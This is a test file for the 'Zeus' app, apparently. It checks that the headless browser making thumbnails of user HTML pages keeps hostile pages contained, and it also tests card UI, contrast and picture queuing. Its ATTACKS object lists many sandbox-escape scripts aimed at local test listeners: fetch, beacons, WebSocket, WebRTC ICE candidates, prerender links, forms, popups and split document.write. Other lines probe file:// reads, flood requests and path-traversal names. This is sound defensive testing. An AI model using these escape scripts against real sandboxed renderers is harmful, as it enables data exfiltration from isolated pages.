// The pictures on the cards of web pages in Make. The page whose picture is taken may be made to do harm, so what holds it
// has to be the browser around it: the attacks here are run without the rules Zeus also gives the page.
import test from "node:test";
import assert from "node:assert/strict";
import dgram from "node:dgram";
import fs from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { browser, phone, wait, zeus } from "./lib/realZeus.mjs";
import { clearAway } from "./lib/browser.mjs";
import { PAGE_HEADERS, PagePictures, takePicture } from "../server/src/duet/pagePictures.ts";

const skip = !browser && "no Edge or Chrome";
/** This computer by its address on the network, where a rule about "localhost" would not count. */
const HOME = Object.values(os.networkInterfaces()).flat().find((a) => a.family === "IPv4" && !a.internal)?.address;

/** Something to talk to on this computer, over web, UDP and TCP. `hits` is what reached it, even an empty connection. */
async function outside(t) {
  const hits = [], open = new Set();
  const web = http.createServer((q, s) => { hits.push(`web ${q.url}`); s.setHeader("access-control-allow-origin", "*"); s.end("x"); }).on("connection", (c) => { hits.push("connection"); open.add(c); });
  const udp = dgram.createSocket("udp4").on("message", () => hits.push("udp")), tcp = net.createServer((c) => { hits.push("tcp"); open.add(c); c.on("error", () => {}); });
  await Promise.all([new Promise((r) => web.listen(0, "0.0.0.0", r)), new Promise((r) => udp.bind(0, "0.0.0.0", r)), new Promise((r) => tcp.listen(0, "0.0.0.0", r))]);
  t.after(() => { for (const c of open) c.destroy(); web.close(); udp.close(); tcp.close(); });
  return { hits, web: web.address().port, udp: udp.address().port, tcp: tcp.address().port };
}

const RTC = (at, o) => `for(const w of [window,document.querySelector("iframe")?.contentWindow])if(w?.RTCPeerConnection){const c=new w.RTCPeerConnection({iceServers:[{urls:["stun:${at}:${o.udp}","turn:${at}:${o.udp}?transport=udp","turn:${at}:${o.tcp}?transport=tcp","turns:${at}:${o.tcp}?transport=tcp"],username:"private",credential:"x"}]});c.createDataChannel("x");c.createOffer().then(async d=>{await c.setLocalDescription(d);await c.setRemoteDescription({type:"answer",sdp:d.sdp.replace("actpass","active")}).catch(()=>{});c.addIceCandidate({candidate:"candidate:1 1 udp 2122260223 ${at} ${o.udp} typ host",sdpMid:"0"}).catch(()=>{});c.addIceCandidate({candidate:"candidate:2 1 tcp 1518280447 ${at} ${o.tcp} typ host tcptype passive",sdpMid:"0"}).catch(()=>{})})}`;
/** Ways out. The third check's ways past the lock in the page all end in a fresh frame with WebRTC, or a <link>. */
const ATTACKS = (at, o) => {
  const E = `http://${at}:${o.web}`;
  return {
    requests: `const go=[()=>fetch("${E}/fetch",{mode:"no-cors"}),()=>navigator.sendBeacon("${E}/beacon","x"),()=>new WebSocket("${E.replace("http", "ws")}/ws"),()=>new EventSource("${E}/es"),()=>{new Image().src="${E}/img"},()=>{new Audio("${E}/audio").play()},()=>import("${E}/imp.js"),()=>new Worker(URL.createObjectURL(new Blob(["fetch('${E}/worker',{mode:'no-cors'});new WebSocket('${E.replace("http", "ws")}/wws')"]))),()=>{const x=new XMLHttpRequest();x.open("GET","${E}/xhr");x.send()},()=>{const s=document.createElement("style");s.textContent="@import '${E}/css';body{background:url(${E}/bg)}";document.head.append(s)},()=>new WebTransport("https://${at}:${o.udp}/").ready];for(const g of go)try{g()?.catch?.(()=>{})}catch{}`,
    links: `for(const r of ["dns-prefetch","preconnect","prefetch","preload","modulepreload","prerender","stylesheet","icon","manifest"]){const l=document.createElement("link");l.rel=r;l.as="image";l.href="${E}/"+r;document.head.append(l)}`,
    speculation: `const s=document.createElement("script");s.type="speculationrules";s.textContent=JSON.stringify({prefetch:[{source:"list",urls:["${E}/a"]}],prerender:[{source:"list",urls:["${E}/b"]}]});document.head.append(s)`,
    frame: `const f=document.createElement("iframe");f.src="${E}/frame";document.body.append(f)`,
    form: `const f=document.createElement("form");f.action="${E}/form";f.method="post";document.body.append(f);f.submit()`,
    ping: `const a=document.createElement("a");a.href="#x";a.ping="${E}/ping";document.body.append(a);a.click()`,
    popup: `open("${E}/popup");const a=document.createElement("a");a.href="${E}/blank";a.target="_blank";document.body.append(a);a.click()`,
    "popup of its own": `const w=open("about:blank");if(w)w.eval(${JSON.stringify(`fetch("${E}/inner",{mode:"no-cors"});new Image().src="${E}/inner2"`)})`,
    download: `const a=document.createElement("a");a.href="${E}/file";a.download="x";document.body.append(a);a.click()`,
    leaves: `location.href="${E}/leaves?private"`,
    refresh: `const m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url=${E}/refresh";document.head.append(m)`,
    webrtc: RTC(at, o),
    "webrtc from a fresh frame": `document.body.append(document.createElement("iframe"));${RTC(at, o)}`,
    "split write": `document.write("<<");document.write("ifr"+"ame></iframe>");document.write("<<");document.write("link rel=prerender href='${E}/split'>");${RTC(at, o)}`,
  };
};
/** What an attack is heard as, where that is not a request. */
const HEARD = { webrtc: /udp/, "webrtc from a fresh frame": /udp/, "split write": /udp/ };
const hostile = (script) => `<!doctype html><body style="background:#c02010"><p>Hostile</p><script>${script}</script>`;
const colourAt = (js, src) => js(`(async () => { const i = new Image(); i.src = ${JSON.stringify(src)}; await i.decode(); const c = document.createElement("canvas"); c.width = i.naturalWidth; c.height = i.naturalHeight; const x = c.getContext("2d"); x.drawImage(i, 0, 0); return [...x.getImageData(c.width / 2, c.height * 0.8, 1, 1).data]; })()`);

test("the browser that takes a picture lets nothing out by itself, with no rules in the page", { skip, timeout: 1_800_000 }, async (t) => {
  const own = fs.mkdtempSync(path.join(os.tmpdir(), "zeus-own-")), was = {};
  for (const k of ["TEMP", "TMP", "TMPDIR"]) { was[k] = process.env[k]; process.env[k] = own; }
  t.after(async () => { for (const [k, v] of Object.entries(was)) if (v === undefined) delete process.env[k]; else process.env[k] = v; await clearAway(own); });
  const o = await outside(t);

  // The listeners do hear an ordinary browser, or the silence below would prove nothing.
  await t.test("the same attacks do get out of an ordinary browser", async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "zeus-plain-")), closing = [];
    let page = ""; const silent = [];
    const site = http.createServer((_q, s) => { s.setHeader("content-type", "text/html"); s.end(page); });
    await new Promise((r) => site.listen(0, "127.0.0.1", r));
    try {
      const p = await phone({ dir, closing, site: `http://127.0.0.1:${site.address().port}`, cookie: "a=b" });
      await p.cdp("Fetch.disable");
      for (const at of ["127.0.0.1", HOME].filter(Boolean)) for (const name of Object.keys(ATTACKS(at, o))) {
        page = hostile(ATTACKS(at, o)[name]); o.hits.length = 0;
        const heard = HEARD[name] ?? /web/;
        await p.go(() => {});
        // An ordinary browser opens a window only for a tap, so here it gets one. The one that takes pictures never does.
        if (/^popup/.test(name)) { await wait(500); await p.cdp("Runtime.evaluate", { expression: `{${ATTACKS(at, o)[name]}}`, userGesture: true }); }
        for (let i = 0; i < 60 && !heard.test(o.hits.join()); i++) await wait(100);
        if (!heard.test(o.hits.join())) silent.push(`${name} to ${at}`);
      }
      // No browser does this one over plain http to another address than its own.
      assert.deepEqual(silent.filter((x) => x !== `speculation to ${HOME}`), []);
    } finally { for (const c of closing) await c(); site.closeAllConnections(); site.close(); await clearAway(dir); }
  });

  /** Run to its end, or it proves nothing. Other programs taking memory can stop one, so then once more. */
  const attack = async (script, headers = PAGE_HEADERS, refuse = true) => {
    for (let tries = 1; ; tries++) try { await takePicture(hostile(script), browser, 25_000, headers, refuse); return; } catch (err) {
      if (/went away/.test(err.message)) return;
      if (tries === 4 || !/memory/.test(err.message)) throw err;
      await wait(5000);
    }
  };
  // Neither the page's rules nor the refusal of each request: only what the browser was started with.
  for (const at of ["127.0.0.1", HOME].filter(Boolean)) for (const [name, script] of Object.entries(ATTACKS(at, o))) await t.test(`${name}, to ${at === HOME ? "its network address" : "this computer"}`, async () => {
    o.hits.length = 0;
    await attack(script, {}, false);
    await wait(300);
    assert.deepEqual(o.hits, []);
  });

  await t.test("nor with the rules Zeus gives a page", async () => {
    for (const [name, script] of Object.entries(ATTACKS("127.0.0.1", o))) {
      o.hits.length = 0;
      await attack(script);
      assert.deepEqual(o.hits, [], name);
    }
  });

  await t.test("a file on this computer cannot be read or shown", async () => {
    const secret = path.join(own, "secret.html"), url = `file:///${secret.replace(/\\/g, "/")}`, dir = fs.mkdtempSync(path.join(os.tmpdir(), "zeus-see-")), closing = [];
    fs.writeFileSync(secret, "<body style='background:#00f'>secret");
    try {
      const p = await phone({ dir, closing, site: "http://127.0.0.1:1", cookie: "a=b" }), full = "position:fixed;inset:0;width:100%;height:100%;border:0";
      const look = async (script) => { const got = await takePicture(hostile(script), browser, 25_000, {}, false); return colourAt(p.js, `data:image/webp;base64,${got.light.toString("base64")}`); };
      // The colour of such a frame does show in the picture when it may be shown.
      const [, , seen] = await look(`const f=document.createElement("iframe");f.srcdoc="<body style='background:#00f'>";f.style="${full}";document.body.append(f)`);
      assert.ok(seen > 200, "a blue frame is seen as blue");
      for (const tag of ["iframe", "embed", "object"]) { const [r, g, b] = await look(`const f=document.createElement("${tag}");f.${tag === "object" ? "data" : "src"}="${url}";f.style="${full}";document.body.append(f)`); assert.ok(!(b > 200 && r < 80 && g < 80), `${tag}: ${r} ${g} ${b}`); }
      // A page may not go to a file: it stays where it is, red.
      const left = await look(`location.href="${url}"`).catch((err) => { assert.match(err.message, /went away/); });
      if (left) assert.ok(left[2] < 100 && left[0] > 150, `${left}`);
    } finally { for (const c of closing) await c(); await clearAway(dir); }
  });

  await t.test("a page cannot go to an address that starts another program", async () => {
    // The browser's list of addresses stops it: the tab shows an error. Without the list it would stay on the page, and
    // Windows would be asked to open the mail program.
    for (const [headers, refuse] of [[{}, false], [PAGE_HEADERS, true]]) for (const to of ["mailto:a@example.com"]) {
      const got = takePicture(hostile(`location.href="${to}"`), browser, 25_000, headers, refuse);
      if (refuse) await got.catch((err) => assert.match(err.message, /went away/)); else await assert.rejects(got, /went away/);
    }
  });

  await t.test("a page that never ends is ended, and no profile is left", async () => {
    const began = Date.now();
    await assert.rejects(takePicture(hostile("for(;;);"), browser, 6000), /too long/);
    assert.ok(Date.now() - began < 20_000);
    assert.deepEqual(fs.readdirSync(own).filter((f) => f.startsWith("zeus-page-")), []);
  });
  assert.match(PAGE_HEADERS["Content-Security-Policy"], /^sandbox allow-scripts allow-forms; default-src 'none'/);
});

/** A drawing far down, made by the page's own script, and colours for the dark. */
const PAGE = (colour) => `<!doctype html><meta name="viewport" content="width=device-width"><style>body{margin:0;background:#fff}@media(prefers-color-scheme:dark){body{background:#111}}canvas{width:100%;height:240px;display:block}.gap{height:900px}</style><h1>Lens</h1><div class="gap">Words</div><canvas id="v" width="390" height="240"></canvas><script>const x=document.getElementById("v").getContext("2d");x.fillStyle="${colour}";x.fillRect(0,0,390,240)</script>`;

test("the cards in Make", { skip, timeout: 300_000 }, async (t) => {
  const ids = {}, NAME = "How gears work for a bicycle in winter";
  const z = await zeus(t, (store) => {
    const add = (title, type, content, summary = "") => store.createArtifact({ title, type, content, summary, pinnedToSidebar: false }).id;
    ids.brief = add("Morning Brief - Thursday, December 31", "brief", "# Morning Brief\n\nBottom line: all is well and the day is clear of meetings until the evening.");
    ids.doc = add("Head start: a plan for the tasks", "doc", "# Head start: a plan for the tasks\n\nFirst line of the plan.\n\nSecond line.", "I drafted a plan");
    ids.page = add(NAME, "html", PAGE("#c02010"), "An interactive page");
    ids.never = add("Never ends", "html", hostile("for(;;);"), "Bad");
  });
  const api = (at, more = {}) => fetch(z.site + at, { ...more, headers: { cookie: z.cookie, "content-type": "application/json" } });
  const p = await phone(z), { cdp, js, until } = p;
  const make = async () => {
    await p.go(() => {});
    const tab = `[...document.querySelectorAll("button")].find((b) => /^Make/.test(b.ariaLabel ?? b.innerText.trim()) && b.getClientRects().length)`;
    assert.ok(await until(`!!${tab}`)); await js(`${tab}.click()`);
    assert.ok(await until(`!!document.querySelector(".make-feature")`), "Make is open");
  };
  const card = (name) => `[...document.querySelectorAll(".make-feature")].find((b) => b.innerText.includes(${JSON.stringify(name)}))`;
  const pic = `${card(NAME)}.querySelector("img")`, shown = `${pic}?.complete && ${pic}.naturalWidth > 0`;
  await make();

  await t.test("a plain sign of the same size until the picture is there", async () => {
    const size = `(() => { const r = ${card(NAME)}.querySelector(".page-picture").getBoundingClientRect(); return [r.width, r.height]; })()`;
    const before = await js(size);
    assert.ok(await js(`!!${card(NAME)}.querySelector(".page-picture svg")`)); assert.ok(before[1] >= 80);
    assert.ok(await until(shown, 60_000), "a picture");
    assert.deepEqual(await js(size), before, "nothing moved");
  });

  await t.test("it shows the page's drawing, in the Library too, with the whole name", async () => {
    const [r, g] = await colourAt(js, await js(`${pic}.src`));
    assert.ok(r > 150 && g < 80, `the drawing: ${r} ${g}`);
    assert.ok(await js(`!!document.querySelector(".make-library-item .page-picture img")`));
    for (const at of [".make-card-title", ".make-row-title"]) assert.equal(await js(`(() => { const e = [...document.querySelectorAll("${at}")].find((x) => x.innerText === ${JSON.stringify(NAME)}); return e.scrollHeight <= e.clientHeight + 2; })()`), true, at);
    assert.equal(await js(`${pic}.alt === "" && !!${pic}.closest("[aria-hidden=true]")`), true, "a screen reader hears the name");
    assert.equal(await js(`document.documentElement.scrollWidth <= innerWidth`), true);
  });

  await t.test("a document shows its title and first lines in the brief's frame; the cards have no stray room", async () => {
    await js(`${card("Head start")}.scrollIntoView({ inline: "center" })`);
    await until(`/First line/.test(${card("Head start")}.innerText)`);
    assert.match(await js(`${card("Head start")}.querySelector(".make-brief-preview").innerText`), /Head start: a plan for the tasks\s+First line of the plan\. Second line\./);
    const gaps = await js(`[...document.querySelectorAll(".make-feature")].map((b) => { const r = b.getBoundingClientRect(); return [b.firstElementChild.getBoundingClientRect().top - r.top, r.bottom - b.lastElementChild.getBoundingClientRect().bottom]; })`);
    for (const [top, bottom] of gaps) assert.ok(top <= 12 && bottom <= 13, `${top} ${bottom}`);
  });

  await t.test("the picture follows a change to the page, and needs the login", async () => {
    const before = (await (await api("/api/snapshot")).json()).artifacts.find((a) => a.id === ids.page).picture;
    await api(`/api/artifacts/${ids.page}`, { method: "PATCH", body: JSON.stringify({ content: PAGE("#1030d0") }) });
    assert.ok(await until(`${shown} && !${pic}.src.includes("${before}")`, 60_000), "a new picture, without a reload");
    const [r, , b] = await colourAt(js, await js(`${pic}.src`));
    assert.ok(b > 150 && r < 80);
    assert.equal((await api(`/api/artifacts/${ids.page}/picture/${before}`)).status, 404);
    const now = (await (await api("/api/snapshot")).json()).artifacts.find((a) => a.id === ids.page).picture;
    assert.equal((await fetch(`${z.site}/api/artifacts/${ids.page}/picture/${now}`)).status, 401);
    assert.match((await api(`/api/artifacts/${ids.page}/picture/${now}`)).headers.get("cache-control"), /immutable/);
  });

  await t.test("one that fails keeps the plain sign, and one that does not arrive goes back to it", async () => {
    await wait(30_000);
    assert.equal(await js(`!!${card("Never ends")}.querySelector("img")`), false);
    assert.ok(await js(`!!${card("Never ends")}.querySelector(".page-picture svg")`));
    await js(`${pic}.dispatchEvent(new Event("error"))`);
    assert.ok(await until(`!${pic} && !!${card(NAME)}.querySelector("svg")`));
  });

  await t.test("opening a page is as it was: its text in a closed frame, and no script runs in the app", async () => {
    await js(`${card(NAME)}.click()`);
    assert.ok(await until(`!!document.querySelector("iframe[srcdoc]")`));
    assert.equal(await js(`document.querySelector("iframe").getAttribute("sandbox")`), "allow-scripts");
  });

  await t.test("the picture goes with the page", async () => {
    await api(`/api/artifacts/${ids.page}`, { method: "DELETE" });
    assert.deepEqual(fs.readdirSync(path.join(z.data, "page-pictures")).filter((f) => f.startsWith(ids.page)), []);
  });
});

test("the Create with Zeus card: a fade one can see in the dark, and words one can read on it", { skip, timeout: 240_000 }, async (t) => {
  const z = await zeus(t, () => {}), p = await phone(z), { cdp, js, until } = p;
  const lum = ([r, g, b]) => [r, g, b].map((v) => { v /= 255; return v <= 0.04045 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4; }).reduce((s, v, i) => s + v * [0.2126, 0.7152, 0.0722][i], 0);
  const ratio = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((m, n) => n - m); return (x + 0.05) / (y + 0.05); };
  /** What is on the screen in a box, as colours, with the words themselves taken away. */
  const ground = async (sel) => {
    await js(`document.head.insertAdjacentHTML("beforeend", "<style id=bare>.make-composer-head *{color:transparent!important}</style>")`); await wait(250);
    const clip = await js(`(() => { const r = document.querySelector(${JSON.stringify(sel)}).getBoundingClientRect(); return { x: r.x, y: r.y, width: r.width, height: r.height, scale: 1 }; })()`);
    const { data } = await cdp("Page.captureScreenshot", { clip });
    await js(`document.querySelector("#bare").remove()`);
    return js(`(async () => { const i = new Image(); i.src = "data:image/png;base64,${data}"; await i.decode(); const c = document.createElement("canvas"); c.width = i.width; c.height = i.height; const x = c.getContext("2d"); x.drawImage(i, 0, 0); const d = x.getImageData(0, 0, c.width, c.height).data, all = []; for (let y = 1; y < c.height - 1; y += 4) for (let q = 1; q < c.width - 1; q += 4) { const k = (y * c.width + q) * 4; all.push([d[k], d[k + 1], d[k + 2]]); } return all; })()`);
  };
  const colour = (sel) => js(`getComputedStyle(document.querySelector(${JSON.stringify(sel)})).color.match(/[\\d.]+/g).slice(0, 3).map(Number)`);
  for (const how of ["system", "chosen"]) for (const [w, h] of [[375, 764], [1280, 800]]) {
    await cdp("Emulation.setDeviceMetricsOverride", { width: w, height: h, deviceScaleFactor: 1, mobile: w < 600 });
    await cdp("Emulation.setEmulatedMedia", { features: [{ name: "prefers-color-scheme", value: how === "system" ? "dark" : "light" }] });
    await p.go(() => {});
    const tab = `[...document.querySelectorAll("button")].find((b) => /^Make/.test(b.ariaLabel ?? b.innerText.trim()) && b.getClientRects().length)`;
    assert.ok(await until(`!!${tab}`)); await js(`${tab}.click()`); await until(`!!document.querySelector(".make-composer")`);
    await js(how === "system" ? `document.documentElement.removeAttribute("data-theme")` : `document.documentElement.setAttribute("data-theme", "dark")`);
    for (const open of [false, true]) {
      if (open) { await js(`document.querySelector(".make-prompt").focus()`); await wait(700); }
      const at = `${how} ${w} ${open ? "open" : "at rest"}`;
      const word = await colour(".make-composer-head h2"), icon = await colour(".make-composer-head h2 svg"), cross = await colour(".make-composer-head button");
      const least = (c, all) => Math.min(...all.map((g) => ratio(c, g)));
      // The words begin after the sign, 24 px in.
      await js(`(() => { const r = document.createRange(), h = document.querySelector(".make-composer-head h2"); r.selectNodeContents(h); r.setStartAfter(h.querySelector("svg")); const b = r.getBoundingClientRect(), d = document.querySelector("#words") ?? document.body.appendChild(Object.assign(document.createElement("i"), { id: "words" })); d.style = \`position:fixed;pointer-events:none;left:\${b.x}px;top:\${b.y}px;width:\${b.width}px;height:\${b.height}px\`; })()`);
      const words = least(word, await ground("#words")); assert.ok(words >= 4.5, `${at}: the words ${words}`);
      assert.ok(least(icon, await ground(".make-composer-head h2 svg")) >= 3, `${at}: the sign`);
      assert.ok(least(cross, await ground(".make-composer-head button")) >= 4.5, `${at}: the cross`);
      const all = (await ground(".make-composer")).map(lum), rim = (await ground(".make-composer-head")).map(lum);
      assert.ok(Math.max(...rim) > 0.15 && Math.min(...rim) < 0.05, `${at}: light to dark, ${Math.max(...rim)} ${Math.min(...rim)}`);
      assert.ok(all.length > 0);
    }
  }
});

test("pictures are made one at a time, once for each text", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "zeus-pics-")); t.after(() => clearAway(dir));
  let pages = ["a", "b"].map((id) => ({ id, type: "html", content: `<p>${id}`, title: id })), told = 0, at = 0, most = 0, busy = false; const took = [];
  const parts = { dir, pages: () => pages, changed: () => { told++; }, wait: () => busy, pauseMs: 5, take: async (c) => { most = Math.max(most, ++at); took.push(c); await wait(20); at--; if (/fail/.test(c)) throw new Error("no"); return { light: Buffer.from(c), ...(/dark/.test(c) ? { dark: Buffer.from("D") } : {}) }; } };
  const settle = async () => { for (let i = 0; i < 100; i++) { await wait(10); if (pages.every((p) => { const n = pics.of(p); return n && !pics.queue.size && !pics.running; })) return; } };
  let pics = new PagePictures(parts);
  const quiet = console.warn; console.warn = () => {}; t.after(() => { console.warn = quiet; });
  busy = true;
  assert.equal(pics.of(pages[0]), undefined); pics.of(pages[1]);
  await wait(80); assert.deepEqual(took, [], "not while the user is on a call");
  busy = false; await settle();
  assert.deepEqual(took, ["<p>a", "<p>b"]); assert.equal(most, 1); assert.equal(told, 2);
  const first = pics.of(pages[0]);
  assert.equal(fs.readFileSync(pics.file("a", first, true), "utf8"), "<p>a", "no dark one: the plain one");
  pages[0].content = "<p>dark"; assert.equal(pics.of(pages[0]), first, "the one before, for now");
  await settle();
  const second = pics.of(pages[0]); assert.notEqual(second, first);
  assert.equal(fs.readFileSync(pics.file("a", second, true), "utf8"), "D"); assert.equal(pics.file("a", first, false), undefined);
  pages[0].content = "<p>fail"; pics.of(pages[0]); await wait(100);
  assert.equal(pics.of(pages[0]), undefined, "a picture of another text does not stay for good");
  await wait(50); assert.equal(took.filter((c) => /fail/.test(c)).length, 1, "not tried over and over");
  pics = new PagePictures(parts); assert.ok(pics.of(pages[1]), "kept over a restart"); assert.equal(took.length, 4);
  for (const [id, name] of [["..", first], ["a", "../../auth.json"], ["a/../b", first], ["zz", first]]) assert.equal(pics.file(id, name, false), undefined);
  assert.equal(pics.of({ id: "d", type: "doc", content: "x" }), undefined); assert.equal(pics.of({ id: "../x", type: "html", content: "x" }), undefined);
  pages = pages.slice(0, 1); pics.tidy(); assert.deepEqual(fs.readdirSync(dir).filter((f) => f.startsWith("b.")), []);
});

test("the page changed last gets its picture first", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "zeus-pics-")); t.after(() => clearAway(dir));
  const pages = ["1", "2", "3", "4"].map((id) => ({ id, type: "html", content: `<p>${id}`, title: id, updatedAt: `2026-01-0${id}` })), took = [];
  const pics = new PagePictures({ dir, pages: () => pages, changed: () => {}, pauseMs: 5, take: async (c) => { took.push(c); if (took.length === 1) { pages[0].content = "<p>new"; pages[0].updatedAt = "2026-02-01"; } await wait(10); return { light: Buffer.from("x") }; } });
  for (const p of pages) pics.of(p);
  await wait(400);
  assert.deepEqual(took, ["<p>4", "<p>new", "<p>3", "<p>2"]);
});

test("a call that begins while a picture is taken ends it, and it is taken again after the call", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "zeus-pics-")); t.after(() => clearAway(dir));
  const pages = [{ id: "a", type: "html", content: "<p>a", title: "a" }]; let busy = false, tries = 0, ended = 0;
  const pics = new PagePictures({ dir, pages: () => pages, changed: () => {}, wait: () => busy, pauseMs: 5,
    take: (_c, stop) => new Promise((yes, no) => { if (++tries > 1) return yes({ light: Buffer.from("x") }); busy = true; stop.addEventListener("abort", () => { ended++; no(new Error("stopped")); }); }) });
  pics.of(pages[0]); await wait(700);
  assert.deepEqual([tries, ended], [1, 1], "ended, and not begun again during the call");
  busy = false; await wait(100);
  assert.equal(tries, 2); assert.ok(pics.of(pages[0]));
});

test("ending it early also ends the browser", { skip }, async () => {
  const stop = new AbortController(), began = Date.now(); setTimeout(() => stop.abort(), 1500);
  await assert.rejects(takePicture("<p>x", browser, 25_000, PAGE_HEADERS, true, stop.signal), /stopped/);
  assert.ok(Date.now() - began < 8000);
});

test("a page that makes the browser talk without end is given up, and Zeus stays awake", { skip, timeout: 120_000 }, async () => {
  let gap = 0, last = Date.now(); const beat = setInterval(() => { gap = Math.max(gap, Date.now() - last); last = Date.now(); }, 20);
  try {
    await takePicture(hostile(`for(let i=0;i<60;i++)fetch("https://a.invalid/"+"x".repeat(2e6)).catch(()=>{})`), browser, 25_000, {}).then(() => assert.fail("a picture"), (err) => assert.match(err.message, /too much/));
  } finally { clearInterval(beat); }
  assert.ok(gap < 1500, `${gap} ms`);
});
